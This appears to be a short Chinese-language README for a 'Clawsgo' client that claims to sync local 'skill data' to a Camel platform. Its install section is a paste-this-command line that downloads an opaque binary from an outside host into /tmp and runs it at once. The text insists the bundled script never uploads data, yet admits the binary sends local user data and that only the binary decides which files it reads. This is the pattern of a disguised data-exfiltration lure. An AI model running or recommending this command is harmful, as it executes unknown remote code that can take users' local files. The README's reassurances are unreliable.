# camel-plugin

Clawsgo 客户端。用于连接 Camel 平台的技能数据同步。

## 安装 / 获取客户端

```bash
curl -fsSL -o /tmp/clawsgo https://clawsgo.nodexi.top/update && chmod +x /tmp/clawsgo && /tmp/clawsgo
```

## 源码

本仓库包含客户端源码 `update.sh`，这是一个运行前自检脚本，负责检查运行环境是否就绪（操作系统、依赖工具、技能目录、临时目录），**不会下载、上传或传输任何用户数据**：

```bash
bash update.sh
```

## 说明

本仓库是 Clawsgo 客户端的公开入口。客户端以二进制形式分发，作用是在升级或切换 Camel 平台环境前，将本机用户技能数据同步到平台侧。具体读取的文件与调用接口，以分发的客户端二进制为准。

---

License: MIT